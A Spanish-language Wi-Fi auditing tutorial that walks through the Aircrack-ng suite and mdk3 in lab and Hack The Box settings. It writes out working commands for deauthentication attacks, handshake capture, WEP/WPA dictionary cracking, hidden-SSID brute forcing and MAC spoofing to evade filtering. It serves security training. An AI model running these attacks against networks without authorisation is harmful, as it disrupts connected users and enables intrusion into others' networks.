Aircrack-ng es una suite de auditoría de redes inalámbricas que incluye múltiples herramientas especializadas. Su versatilidad y potencia permiten realizar pruebas de seguridad exhaustivas sobre tu propia infraestructura Wi-Fi.

Para dominar **Aircrack-ng**, el enfoque ideal es entender que no se trata de un único programa, sino de una "navaja suiza" donde cada herramienta cumple un rol específico dentro del ciclo de auditoría.

### 1. Airmon-ng: Gestión del Modo Monitor

**Airmon-ng** es una utilidad esencial de la suite Aircrack-ng, diseñada para habilitar el **modo monitor** en las interfaces de red inalámbricas. Su función principal es permitir que la tarjeta de red capture todo el tráfico Wi-Fi dentro de su alcance.

A diferencia del **modo administrado (managed)** (donde la interfaz solo procesa las tramas dirigidas específicamente a su dirección MAC), el modo monitor deshabilita los filtros de hardware. Esto permite interceptar todos los paquetes de datos detectados en el aire, sin importar su destino original.

##### Habilitando el Modo Monitor

Podemos usar `airmon-ng` para listar las interfaces disponibles y activar el modo monitor. Para habilitarlo en una interfaz específica (por ejemplo, un adaptador externo `wlan1`):

```bash
sudo airmon-ng start wlan1
```

<img src="/budahacksecurity/uploads/md_images/air/air.png" style="max-width:100%; border-radius:8px;">

**Verificación:** Para confirmar el cambio, usa la utilidad `iwconfig`. Notarás que el campo _Mode_ mostrará _Monitor_:

```bash
iwconfig wlan1
```

<img src="/budahacksecurity/uploads/md_images/air/air2.png" style="max-width:100%; border-radius:8px;">

##### Gestión de Procesos que Interfieren

Al activar el modo monitor, algunos procesos del sistema (como NetworkManager o wpa_supplicant) pueden interferir, intentando recuperar el control de la tarjeta o cambiando automáticamente el canal.

- **Verificar procesos:** `sudo airmon-ng check`
- **Matar procesos conflictivos:** Si experimentas inestabilidad, usa el siguiente comando para "limpiar" el entorno:

```bash
sudo airmon-ng check kill
```

#### Modo Monitor en Canales Específicos

Si ya conoces el objetivo, puedes configurar la tarjeta para que escuche únicamente en un canal específico. Esto es más eficiente que el escaneo multicanal:

```
sudo airmon-ng start wlan1 6

PHY     Interface   Driver      Chipset

phy2    wlan1       rtl8xxxu    Realtek Semiconductor Corp. RTL8188EUS 802.11n Wireless Network Adapter
    (mac80211 monitor mode already enabled for [phy2]wlan1 on [phy2]6)
```

##### Deshabilitando el Modo Monitor

Para devolver la tarjeta a su estado normal (modo administrado), simplemente detén el servicio en la interfaz virtual:

```bash
sudo airmon-ng stop wlan1
```

Finalmente, verifica con `iwconfig` que el nombre ha vuelto a la normalidad y que el modo es nuevamente _Managed_.

<img src="/budahacksecurity/uploads/md_images/air/air3.png" style="max-width:100%; border-radius:8px;">


### 2. Airodump-ng: Captura de Paquetes y Escaneo de Redes

**Airodump-ng** es una herramienta especializada en la captura de tramas **802.11** en crudo. Su función principal es la recolección de Vectores de Inicialización (IVs) en redes WEP y, más comúnmente, la captura del **4-way Handshake** en redes WPA/WPA2/WPA3.

Además de la captura, genera archivos de registro (como `.cap`, `.csv` y `.kismet`) que contienen información detallada sobre los Puntos de Acceso (APs) y los clientes conectados, facilitando el análisis posterior o el uso de scripts personalizados.

##### Información Proporcionada Durante el Escaneo

Al ejecutar `airodump-ng`, la interfaz se divide en dos secciones: la parte superior muestra los **Puntos de Acceso** y la parte inferior muestra los **Clientes (Stations)**.

##### Campos del Punto de Acceso (AP):

- **BSSID:** Dirección MAC física del punto de acceso.
- **PWR (Potencia):** Nivel de señal recibida. Cuanto más cerca de 0, más fuerte es la señal (por ejemplo, -30 es excelente, -80 es débil).
- **Beacons:** Número de paquetes de anuncio enviados por el AP para anunciar su existencia.
- **#Data:** Número de paquetes de datos capturados (útil para detectar actividad real en la red).
- **#/s:** Número de paquetes de datos capturados por segundo durante los últimos 10 segundos.
- **CH (Canal):** Canal en el que opera la red.
- **MB (Ancho de Banda Máximo):** Velocidad máxima soportada por el AP.
- **ENC (Cifrado):** Algoritmo de cifrado utilizado (WPA2, WPA3, OPN, WEP).
- **CIPHER:** Cifrador detectado (CCMP, TKIP, etc.).
- **AUTH:** Tipo de autenticación (PSK, MGT, SAE).
- **ESSID:** El nombre de la red Wi-Fi.

##### Campos de Cliente (STATIONS):

- **STATION:** Dirección MAC del dispositivo cliente conectado.
- **RATE:** Velocidad de transferencia de datos entre el cliente y el AP.
- **LOST:** Número de paquetes perdidos debido a interferencia o señal débil.
- **Packets:** Total de paquetes enviados por el cliente.
- **Notes:** Información adicional relevante, como la detección de **EAPOL** (Handshake) o capturas de **PMKID**.
- **PROBES:** Redes que el cliente está buscando activamente o a las que se ha conectado previamente.

##### Ejecutando Airodump-ng

Para usar **airodump-ng**, el modo monitor debe estar activo en nuestra interfaz de red inalámbrica:

```
sudo airmon-ng start wlan1
```

Una vez habilitado, ejecuta el escaneo general para identificar objetivos:

```
sudo airodump-ng wlan1mon
```

**Salida:**

```
 CH  9 ][ Elapsed: 12 s ][ 2026-05-01 15:30

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 AA:BB:CC:11:22:33  -42       54      102    5   6  54e  WPA2 CCMP   PSK  ByteZero_Lab
 DE:AD:BE:EF:00:01  -65       22        0    0  11  54   WPA2 CCMP   PSK  Guest_Network

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 AA:BB:CC:11:22:33  00:11:22:33:44:55  -38   54-54      0      254   EAPOL  ByteZero_Lab
```

Observando la salida anterior, podemos ver que hay 2 puntos de acceso (APs) disponibles: **ByteZero_Lab** y **Guest_Network**, ambos usando cifrado **WPA2 CCMP**.

En la sección de estaciones, vemos que el cliente con MAC `00:11:22:33:44:55` está conectado a la red `AA:BB:CC:11:22:33` (ByteZero_Lab). La nota **EAPOL** indica que se ha detectado el intercambio de claves necesario para un intento posterior de cracking.

##### Escaneando Canales Específicos

Para enfocarse en un solo canal y evitar que la tarjeta "salte" entre frecuencias (perdiendo paquetes), usa la bandera `-c`:

```
sudo airodump-ng -c 11 wlan1mon
```

**Salida:**

```
 CH 11 ][ Elapsed: 4 s ][ 2026-05-01 15:35

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 DE:AD:BE:EF:00:01  -50       15       12    2  11  54   WPA2 CCMP   PSK  Guest_Network
```

También puedes especificar múltiples canales separados por comas:

```
sudo airodump-ng -c 1,6,11 wlan1mon
```

##### Escaneando en Bandas de 5 GHz

Por defecto, airodump-ng escanea la banda de **2.4 GHz**. Si tu adaptador soporta **5 GHz**, puedes especificarlo con el parámetro `--band`:

- **a:** Frecuencia de 5 GHz.
- **b/g:** Frecuencia de 2.4 GHz.

```
sudo airodump-ng wlan1mon --band a
```

**Ejemplo de salida (Banda de 5 GHz):**

```
 CH 149 ][ Elapsed: 8 s ][ 2026-05-01 15:40

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 FE:ED:CB:A9:87:65  -35       80      450   20 149  270  WPA3 AES    SAE  HighSpeed_5G
```

##### Guardando la Salida en un Archivo

Para realizar un análisis posterior o usar `aircrack-ng`, es esencial guardar la captura en disco usando el parámetro `-w` (write):

```
sudo airodump-ng -c 6 --bssid AA:BB:CC:11:22:33 -w captura_ByteZero wlan1mon
```

**Resultado:** Este comando creará varios archivos en tu directorio actual:

1. `captura_ByteZero-01.cap` — Contiene los paquetes capturados (el archivo más importante).
2. `captura_ByteZero-01.csv` — Datos de la red en formato texto.
3. `captura_ByteZero-01.kismet.netxml` — Para herramientas compatibles con Kismet.


### 3. Airgraph-ng: Visualización de Inteligencia Inalámbrica

Imagina que `airodump-ng` llenó tu pantalla con filas y columnas de MACs, canales y tipos de cifrado. Eso es útil, pero difícil de leer de un vistazo. Airgraph-ng es una herramienta que toma exactamente ese archivo CSV generado por `airodump-ng` (usando su opción `-w`) y lo convierte en un gráfico visual que muestra las relaciones entre clientes y puntos de acceso. En el laboratorio ByteZero, esto nos permite mapear la superficie de ataque en segundos en lugar de analizar manualmente líneas de texto.

**Soporta exactamente dos tipos de gráficos:**

##### Gráfico de Relación Cliente-AP (CAPR)

**¿Qué muestra?** Un mapa visual de qué dispositivos (clientes) están conectados a qué puntos de acceso (APs) en el momento de la captura.

Este gráfico está centrado en el cliente, por lo que no verás ningún AP que no tenga dispositivos conectados a él. Es decir, si un router está encendido pero nadie está conectado a él en ese momento, simplemente no aparecerá. Esto es normal y esperado.

**Codificación de colores del AP** — verificada directamente desde el código fuente y la documentación oficial:

|Color|Tipo de Cifrado|
|---|---|
|Verde|WPA (WPA/WPA2/WPA3)|
|Amarillo|WEP|
|Rojo|Red abierta (sin cifrado)|
|Negro|Cifrado desconocido|

Nuestro objetivo `ByteZero_Lab`, usando WPA2, aparecerá en **verde**.

```bash
sudo airgraph-ng -i captura_ByteZero-01.csv -g CAPR -o ByteZero_CAPR.png
```

Desglose del comando:

- `-i captura_ByteZero-01.csv` → archivo de entrada (CSV de airodump-ng, **no** el .pcap)
- `-g CAPR` → tipo de gráfico: relación cliente–AP
- `-o ByteZero_CAPR.png` → imagen de salida en formato PNG

Al ejecutarlo, verás esta advertencia en pantalla: `**** WARNING Images can be large, up to 12 Feet by 12 Feet****`. Esto es normal; el tiempo de procesamiento depende de la cantidad de datos capturados.

<img src="/budahacksecurity/uploads/md_images/air/air4.png" style="max-width:100%; border-radius:8px;">

##### Gráfico de Probes Comunes (CPG)

**¿Qué muestra?** Las probe requests — señales que los dispositivos emiten constantemente mientras buscan redes conocidas, incluso cuando no están conectados a ninguna.

El CPG muestra los nombres de las redes que los dispositivos Wi-Fi cercanos están buscando activamente. Esto puede revelar una lista de redes a las que un cliente se conecta habitualmente, aunque no estén presentes actualmente en el entorno.

Desde la perspectiva de un análisis de seguridad, esto es muy valioso: si un dispositivo (por ejemplo, la MAC `00:11:22:33:44:55`) está enviando probes buscando la red `HomeOfJohn`, sabemos que ese dispositivo frecuenta esa red fuera de nuestro entorno, lo que nos da información sobre los hábitos de conectividad del usuario.

```bash
sudo airgraph-ng -i captura_ByteZero-01.csv -g CPG -o ByteZero_CPG.png
```

La única diferencia respecto al comando anterior es `-g CPG` en lugar de `-g CAPR`. Los demás parámetros funcionan de la misma manera.

<img src="/budahacksecurity/uploads/md_images/air/air5.png" style="max-width:100%; border-radius:8px;">

#### Flujo de Trabajo Completo

Para aclarar cómo encaja airgraph-ng en el proceso:

```
airmon-ng → monitor mode
      ↓
airodump-ng → captures and generates captura_ByteZero-01.csv
      ↓
airgraph-ng → converts CSV into PNG graph
      ↓
Visual analysis → identification of nodes, relationships, and vulnerabilities
```

Al convertir los datos capturados en formato gráfico, se obtiene una comprensión más clara de la estructura de la red, facilitando la planificación de evaluaciones de seguridad más dirigidas y efectivas.


### 4. Aireplay-ng: Generador de Tráfico e Inyección de Paquetes

**Aireplay-ng** es la herramienta de la suite Aircrack-ng encargada de inyectar y reproducir tramas en redes inalámbricas. Su función principal es generar tráfico de forma artificial para facilitar la captura de Vectores de Inicialización (IVs) necesarios para romper WEP, o forzar la generación de un **WPA 4-way handshake** mediante ataques de desautenticación. También puede obtener paquetes de dos fuentes: directamente de la tarjeta inalámbrica en tiempo real, o leyéndolos desde un archivo `.pcap` capturado previamente.

##### Prueba de Inyección de Paquetes

Antes de lanzar cualquier ataque, es esencial verificar que tu adaptador inalámbrico sea capaz de inyectar tráfico correctamente. Si el adaptador está en un canal diferente al del AP objetivo, el comando no producirá ninguna salida y parecerá colgado — asegúrate primero de estar en el canal correcto.

Sincroniza la interfaz con el canal del objetivo (canal 6 para nuestro laboratorio):

```bash
# Option 1: restart airmon-ng pointing to the channel
sudo airmon-ng stop wlan1mon
sudo airmon-ng start wlan1 6

# Option 2: use iw for greater precision without restarting
sudo iw dev wlan1mon set channel 6
```

> **Nota:** Se recomienda ejecutar el comando `stop` antes que `start` para evitar la creación de múltiples interfaces virtuales (VAPs), lo cual puede causar conflictos de drivers.

Ejecuta la prueba de inyección:

```bash
sudo aireplay-ng --test wlan1mon
```

> Si la salida muestra **Injection is working!**, tu tarjeta puede enviar tramas exitosamente. Si la prueba falla con un AP específico, prueba con otro de la lista — no todos los APs responden a la prueba de la misma manera.

##### Ataque de Desautenticación (Attack -0)

El ataque de desautenticación explota una debilidad fundamental del estándar 802.11: las tramas de desautenticación **no están autenticadas criptográficamente**, por lo que cualquier dispositivo puede enviarlas suplantando a otro. El ataque opera en dos direcciones simultáneas: envía paquetes al AP suplantando al cliente, y paquetes al cliente suplantando al AP. Ambos extremos terminan la sesión creyendo que el otro la inició. En cuanto el cliente intenta reconectarse automáticamente, capturamos el **4-way handshake**.

#### Escenario del Laboratorio ByteZero

- **BSSID (AP):** `AA:BB:CC:11:22:33` (ByteZero_Lab)
- **STATION (cliente):** `00:11:22:33:44:55`
- **Canal:** 6

##### Ejecutando el Ataque

Mientras mantienes `airodump-ng` ejecutándose en una terminal para capturar tráfico, abre una segunda terminal y lanza:

```bash
sudo aireplay-ng -0 5 -a AA:BB:CC:11:22:33 -c 00:11:22:33:44:55 wlan1mon
```

**Desglose del comando:**

- **`-0 5`:** Ataque de desautenticación enviando 5 ráfagas de paquetes (0 = continuo).
- **`-a AA:BB:CC:11:22:33`:** Dirección MAC del AP objetivo (ByteZero_Lab).
- **`-c 00:11:22:33:44:55`:** Dirección MAC del cliente específico. Si se omite, se desautentican todos los clientes conectados.
- **`wlan1mon`:** Tu interfaz en modo monitor.

> **Consejo:** Siempre que sea posible, especifica la MAC del cliente con `-c`. Desautenticar a todos los clientes indiscriminadamente genera ruido innecesario y puede interrumpir servicios en una red de producción.

##### Capturando el Handshake

Una vez ejecutado el ataque, observarás en la pantalla de `airodump-ng` cómo aumentan los _Lost packets_ del cliente, señalando la desconexión. Inmediatamente después, el cliente se reconecta y la confirmación aparece en la esquina superior derecha:

```
 CH  6 ][ Elapsed: 1 min ][ 2026-05-01 17:00 ][ WPA handshake: AA:BB:CC:11:22:33

 BSSID              PWR  Beacons    #Data  #/s  CH   MB   ENC   CIPHER  AUTH  ESSID

 AA:BB:CC:11:22:33  -40       85      650   15   6  54e  WPA2  CCMP    PSK   ByteZero_Lab
```

El mensaje **WPA handshake: AA:BB:CC:11:22:33** en la esquina superior derecha confirma que el archivo `.cap` contiene los datos necesarios para la fase de cracking con `aircrack-ng`.

##### Ataques Disponibles en aireplay-ng

|Ataque|Nombre|Protocolo|Descripción Técnica|
|---|---|---|---|
|`-0`|Desautenticación|WPA/WPA2|Envía tramas de desautenticación suplantando a ambos extremos (AP y cliente) para forzar la reconexión y capturar el 4-way handshake.|
|`-1`|Autenticación Falsa|WEP|Asocia la MAC del atacante con el AP sin ser un cliente real. No genera paquetes ARP y **no funciona con WPA/WPA2**. Útil cuando no hay clientes legítimos asociados.|
|`-2`|Reproducción Interactiva de Paquetes|WEP|Permite seleccionar manualmente un paquete específico (desde la tarjeta o desde un archivo `.pcap`) y reinyectarlo para generar IVs adicionales.|
|`-3`|Reproducción de Solicitudes ARP|WEP|Captura solicitudes ARP y las reinyecta continuamente contra el AP, generando una avalancha de IVs que acelera el cracking de WEP.|
|`-4`|KoreK ChopChop|WEP|Descifra un paquete WEP sin conocer la clave, revelando el texto plano. No recupera la clave en sí. Algunos APs no son vulnerables.|
|`-5`|Fragmentación|WEP|Obtiene hasta 1500 bytes de PRGA (Pseudo-Random Generation Algorithm). El PRGA se usa con `packetforge-ng` para forjar paquetes e inyectarlos con el fin de generar IVs.|
|`-6`|Caffe Latte|WEP|Ataca al cliente en lugar del AP — permite recuperar la clave WEP **sin tener el AP en alcance**. Captura un ARP del cliente, lo manipula y lo reenvía para provocar tráfico cifrado del cual se extraen IVs.|
|`-7`|Fragmentación Orientada al Cliente|WEP|Variante del ataque de fragmentación dirigida a clientes. Especialmente efectiva en redes ad-hoc y contra clientes softAP.|
|`-8`|Modo de Migración WPA|WEP + WPA|Específico para APs Cisco Aironet en modo de migración, que permiten la coexistencia de clientes WPA y WEP bajo el mismo SSID. No es un ataque genérico contra WPA.|
|`-9`|Prueba de Inyección|N/A|Verifica si el adaptador puede inyectar paquetes. Debe ejecutarse antes de cualquier ataque para confirmar la compatibilidad del hardware.|


### 5. Airdecap-ng: Descifrado de Tráfico y Análisis de Datos

Una vez obtenida la clave de la red (WEP o WPA/WPA2), el siguiente paso lógico en una auditoría es analizar el tráfico capturado para identificar protocolos, credenciales o datos sensibles. **Airdecap-ng** permite descifrar archivos `.cap` o `.pcap`, eliminando las capas de cifrado y las cabeceras inalámbricas 802.11 para que el contenido sea legible en herramientas como Wireshark.

**¿Para qué se usa Airdecap-ng?**

- **Limpieza de capturas abiertas:** Elimina las cabeceras 802.11 de redes sin cifrar, convirtiendo la captura en una trama Ethernet estándar analizable.
- **Descifrado WEP:** Usa la clave hexadecimal obtenida con aircrack-ng para liberar el tráfico cifrado.
- **Descifrado WPA/WPA2:** Usa la passphrase y el ESSID para descifrar los paquetes. Requiere haber capturado previamente el 4-way handshake.

**Opciones Principales**

|Opción|Descripción|
|---|---|
|`-b`|Filtra por la dirección MAC (BSSID) del punto de acceso.|
|`-e`|Nombre de la red objetivo (ESSID).|
|`-p`|Passphrase de WPA/WPA2.|
|`-w`|Clave hexadecimal para redes WEP.|

Al procesar un archivo con Airdecap-ng, se genera automáticamente un nuevo archivo con el sufijo `-dec.cap`. Por ejemplo:

```
captura_ByteZero-01.cap  →  captura_ByteZero-01-dec.cap
```

##### 1. Descifrado de Red WPA2

Usando la passphrase obtenida en la fase de cracking (`ByteZero@2026`), procedemos a descifrar la captura:

```bash
sudo airdecap-ng -p 'ByteZero@2026' -e "ByteZero_Lab" captura_ByteZero-01.cap
```

Salida:

```
Total number of stations seen            1
Total number of packets read           500
Total number of WPA data packets       150
Number of decrypted WPA  packets       150
```

> **Importante:** Si el número de paquetes descifrados es 0, significa que el handshake no estaba completo en el archivo de captura o que la passphrase es incorrecta.

##### 2. Análisis: Antes vs. Después en Wireshark

Es esencial entender la diferencia visual entre ambos archivos al analizarlos:

- **Archivo original cifrado:** Wireshark identifica el protocolo simplemente como `802.11`. No se pueden ver direcciones IP, solo MACs, y el contenido de los datos es completamente ilegible.
- **Archivo descifrado (`-dec.cap`):** Wireshark muestra los protocolos reales: `TCP`, `HTTP`, `DNS`, `ARP`, etc. Las direcciones IP de origen y destino son visibles, permitiendo un análisis forense real del tráfico de red.

##### 3. Limpieza de Red Abierta

Si estás auditando una red sin contraseña, puedes eliminar las cabeceras inalámbricas para obtener una captura equivalente a una red Ethernet estándar, simplificando el análisis posterior en Wireshark:

```bash
sudo airdecap-ng -b AA:BB:CC:11:22:33 captura_abierta.cap
```

> **Nota:** No se especifica ninguna passphrase o clave para redes abiertas. La herramienta solo elimina las cabeceras 802.11, dejando el tráfico en texto claro listo para su inspección.

### 6. Aircrack-ng: El Motor de Descifrado

**Aircrack-ng** es la herramienta central de la suite para la recuperación de claves de redes inalámbricas. Es capaz de atacar redes WEP mediante análisis estadístico de Vectores de Inicialización (IVs), y redes WPA/WPA2-PSK mediante ataques de diccionario. Al operar completamente **offline**, trabaja sobre paquetes ya capturados sin necesitar interacción directa con el objetivo durante el proceso — lo que lo hace indetectable para el AP una vez que la captura está completa.

##### Benchmark del Sistema

Antes de lanzar cualquier ataque de diccionario, vale la pena evaluar el rendimiento de tu CPU para estimar los tiempos reales del proceso.

```bash
aircrack-ng -S
```

Si el sistema devuelve, por ejemplo, `1,628,101 k/s`, tu CPU puede probar aproximadamente **1.6 millones de passphrases por segundo**. Ten en cuenta que esta velocidad disminuye notablemente si el sistema está bajo carga de otras tareas simultáneas.

> **Nota:** Aircrack-ng usa únicamente la CPU. Si quieres acelerar los ataques de diccionario usando la GPU, herramientas como `hashcat` son considerablemente más eficientes para ese propósito.

##### Cracking de Redes WEP

Aircrack-ng recupera la clave WEP mediante análisis estadístico una vez que se han acumulado suficientes IVs en la captura. La opción `-K` invoca el método **PTW** combinado con el algoritmo KoreK, que es el método estándar actual.

```bash
aircrack-ng -K captura_ByteZero_WEP.ivs
```

```
                        Aircrack-ng 1.7

        [00:00:14] Tested 12850 keys (got 250432 IVs)

   KB    depth   byte(vote)
    0    0/  1   AA(  62) 12(  21) 7F(  18) 0C(  15) 1A(  12)
    1    0/  2   BB(  45) DE(  20) F1(  17) E2(  15) 32(  12)
    2    0/  1   CC(  88) 74(  22) 51(  15) 1B(  13) 73(  11)
    3    0/  1   11( 152) EC(  22) EB(  16) FB(  13) 81(  12)
    4    0/  1   22( 141) 90(  30) 4A(  15) 8F(  14) E9(  13)
    5    0/  1   33(  75) 04(  25) 60(  22) C8(  21) 26(  19)

                 KEY FOUND! [ AA:BB:CC:11:22:33 ]

    Decrypted correctly: 100%
```

Como referencia general, se necesitan entre **20,000 y 40,000 IVs** para WEP de 64 bits, y entre **40,000 y 85,000** para WEP de 128 bits, aunque el método PTW puede lograrlo con menos. Si hay suficientes IVs, la herramienta mostrará `KEY FOUND!` con la clave en formato hexadecimal.

##### Cracking de Redes WPA/WPA2

Para atacar WPA/WPA2-PSK, se requiere el **4-way handshake** capturado previamente con airodump-ng. El proceso es un ataque de diccionario puro: aircrack-ng toma cada entrada de la wordlist, deriva la clave PMK usando el ESSID, y verifica si coincide con los datos del handshake.

> **Importante:** Aircrack-ng puede operar con un handshake parcial (paquetes EAPOL 2+3 o 3+4), aunque un handshake completo de 4 paquetes garantiza una mayor fiabilidad en el proceso.

- Archivo de captura: `captura_ByteZero-01.cap`
- Diccionario: `/usr/share/wordlists/passwords.txt`

```bash
aircrack-ng captura_ByteZero-01.cap -w /home/bda/Desktop/passwords.txt
```

También puedes especificar el BSSID directamente para evitar que aircrack-ng te pida seleccionar manualmente la red cuando hay múltiples handshakes en el archivo:

```bash
aircrack-ng captura_ByteZero-01.cap -w /usr/share/wordlists/passwords.txt -b AA:BB:CC:11:22:33
```

**Salida esperada cuando se encuentra la clave:**

```
                      Aircrack-ng 1.7

      [00:00:10] 5000/14344392 keys tested (1500.20 k/s)

   Master Key  : B1 22 FC D0 EA AA BB C9 A9 F5 86 44 FF 35 E1 10
                 2A 01 D9 C1 0B A5 E0 2E FD F8 CB 5D 73 0C E7 BC

              KEY FOUND! [ ByteZero@2026 ]
```


### 7. Encontrando SSIDs Ocultos

> Los siguientes ejercicios se realizaron en un entorno de laboratorio controlado proporcionado por Hack The Box (HTB). Todos los objetivos y redes utilizados forman parte de la plataforma oficial de HTB y están destinados exclusivamente a la práctica del hacking ético.

En las redes Wi-Fi, el Service Set Identifier (`SSID`) es el nombre que identifica una red inalámbrica en particular. La mayoría de las redes transmiten su SSID para facilitar la conexión de dispositivos; sin embargo, algunas redes eligen ocultarlo como medida de seguridad. Esto no significa que sea imposible descubrirlo — ocultar el SSID es solo una capa superficial de protección.

A continuación veremos cómo encontrar esos SSIDs ocultos usando las herramientas de la suite **Aircrack-ng**.



###### Escaneo

Comenzamos configurando nuestra interfaz en modo monitor:

```bash
sudo airmon-ng start wlan1
```

A continuación lanzamos `airodump-ng` para buscar redes Wi-Fi disponibles:

```bash
sudo airodump-ng wlan1mon
```


<img src="/budahacksecurity/uploads/md_images/air/air6.png" style="max-width:100%; border-radius:8px;">

En la salida observamos la notación **`<length: x>`**, que indica la longitud del nombre de la red Wi-Fi, donde `x` representa el número de caracteres del SSID oculto.

Hay varias maneras de descubrir el SSID oculto. Si hay clientes conectados a la red, podemos usar **aireplay-ng** para enviar solicitudes de desautenticación al cliente. Cuando el cliente se reconecte al AP, **airodump-ng** capturará la solicitud de reasociación y revelará el SSID.

> **Importante:** Los ataques de desautenticación **no funcionan en redes WPA3**, ya que este protocolo implementa **802.11w** (Protected Management Frames, PMF), que autentica criptográficamente las tramas de gestión, incluidas las de desautenticación. En esos casos, podemos recurrir a un ataque de fuerza bruta para determinar el nombre del SSID.

###### Descubriendo SSID Oculto con Deauth

Usando la salida anterior de `airodump-ng`, identificamos un cliente con ID de estación `02:00:00:00:02:00` conectado al BSSID `D8:D6:3D:EB:29:D5`. Usamos **aireplay-ng** para enviar solicitudes de desautenticación a ese cliente, forzando su reconexión y capturando el SSID en el proceso:

```bash
sudo aireplay-ng -0 10 -a D8:D6:3D:E8:29:D5 -c 02:00:00:00:02:00 wlan0mon
```

Una vez que el cliente se reconecta, `airodump-ng` muestra el SSID que anteriormente aparecía oculto.

###### Descubriendo SSID Oculto por Fuerza Bruta con mdk3

Otra manera de descubrir un SSID oculto es mediante un ataque de fuerza bruta con la herramienta `mdk3`. Su sintaxis básica es:

```bash
mdk3 <interface> <test_mode> [test_options]
```

El argumento `p` activa el **modo básico de probe y fuerza bruta de ESSID**. Las opciones disponibles para este modo son:

|**Opción**|**Descripción**|
|---|---|
|`-e`|Especifica un SSID concreto para hacer probe.|
|`-f`|Lee SSIDs candidatos desde un archivo (wordlist).|
|`-t`|Define la dirección MAC del AP objetivo.|
|`-s`|Establece la velocidad de la prueba (por defecto: ilimitada; en fuerza bruta: 300).|
|`-b`|Activa el modo de fuerza bruta completo con el conjunto de caracteres especificado. Recomendado solo para SSIDs cortos.|

**Conjuntos de caracteres disponibles para `-b`:**

- `u` — Solo mayúsculas
- `n` — Solo dígitos
- `a` — Todos los caracteres imprimibles
- `c` — Mayúsculas y minúsculas
- `m` — Mayúsculas, minúsculas y números

**Fuerza bruta con todos los valores posibles:**

```bash
sudo mdk3 wlan0mon p -b u -c 1 -t A2:A6:32:1B:29:D5
```

<img src="/budahacksecurity/uploads/md_images/air/air7.png" style="max-width:100%; border-radius:8px;">

**Fuerza bruta usando una wordlist:**

```bash
sudo mdk3 wlan0mon p -f /opt/wordlist.txt -t D2:A3:32:1B:29:D5
```

<img src="/budahacksecurity/uploads/md_images/air/air8.png" style="max-width:100%; border-radius:8px;">


### 8. Evadiendo el Filtrado de MAC

> Los siguientes ejercicios se realizaron en un entorno de laboratorio controlado proporcionado por Hack The Box (HTB). Todos los objetivos y redes utilizados forman parte de la plataforma oficial de HTB y están destinados exclusivamente a la práctica del hacking ético.

El filtrado de MAC es una medida de seguridad implementada en routers inalámbricos para restringir el acceso a la red exclusivamente a dispositivos cuyas direcciones MAC estén en una lista permitida. Obtener la contraseña de la red es un paso importante, pero si el router tiene este filtrado activo, no podremos conectarnos incluso con la clave correcta — necesitaremos suplantar una dirección MAC autorizada.

Comenzamos escaneando las redes Wi-Fi disponibles:

```bash
sudo airodump-ng wlan0mon
```

> Recuerda que el adaptador de red debe estar en modo monitor antes de ejecutar este comando.

<img src="/budahacksecurity/uploads/md_images/air/air9.png" style="max-width:100%; border-radius:8px;">

Podemos ver que el `ESSID` está disponible y tiene varios clientes conectados. Una vez obtenida la contraseña, al intentar conectarnos el router nos rechaza porque nuestra MAC no está en su lista de acceso.

Para evadir el filtrado de MAC podemos suplantar la dirección MAC de un cliente autorizado. Sin embargo, esto puede generar **colisiones de MAC** — dos dispositivos no pueden coexistir con la misma dirección MAC en la misma red simultáneamente.

Para resolver esto tenemos varias opciones:

- Desconectar al cliente legítimo mediante un ataque de desautenticación, liberando así su dirección MAC.
- Esperar a que el cliente se desconecte por sí solo.
- Verificar si hay una banda de **5 GHz** disponible sin clientes conectados y conectarse directamente a ella.

###### Escaneando Redes en la Banda de 5 GHz

```bash
sudo airodump-ng wlan0mon -b a
```

<img src="/budahacksecurity/uploads/md_images/air/air10.png" style="max-width:100%; border-radius:8px;">

Confirmamos que existe una red en la banda de 5 GHz sin clientes conectados, lo que nos permite suplantar una MAC de la banda de 2.4 GHz sin riesgo de colisión.

Usamos la herramienta [macchanger](https://github.com/alobbs/macchanger) para suplantar nuestra dirección MAC:

**1. Detener el modo monitor:**

```bash
sudo airmon-ng stop wlan0mon
```

**2. Verificar nuestra dirección MAC actual:**

```bash
sudo macchanger wlan0
```

```
Current MAC:   42:00:00:00:05:00 (unknown)
Permanent MAC: 42:00:00:00:05:00 (unknown)
```

**3. Deshabilitar la interfaz:**

```bash
sudo ifconfig wlan0 down
```

**4. Cambiar la dirección MAC a la de un cliente autorizado:**

```bash
sudo macchanger wlan0 -m 72:B4:31:0D:1A:C8
```

```
Current MAC:   42:00:00:00:05:00 (unknown)
Permanent MAC: 42:00:00:00:05:00 (unknown)
New MAC:       72:b4:31:0d:1a:c8 (unknown)
```

**5. Rehabilitar la interfaz:**

```bash
sudo ifconfig wlan0 up
```

```
wlan0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        ether 72:b4:31:0d:1a:c8  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Nos conectamos a la red de la banda de 5 GHz y obtenemos acceso:

```
wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.2.27  netmask 255.255.255.0  broadcast 192.168.2.255
        inet6 fe80::6260:9a2e:9d7f:1983  prefixlen 64  scopeid 0x20<link>
        ether 72:b4:31:0d:1a:c8  txqueuelen 1000  (Ethernet)
        RX packets 10  bytes 1541 (1.5 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 32  bytes 5129 (5.1 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

La dirección IP asignada `192.168.2.27` confirma que el router nos aceptó con la MAC suplantada y nos otorgó acceso a la red.
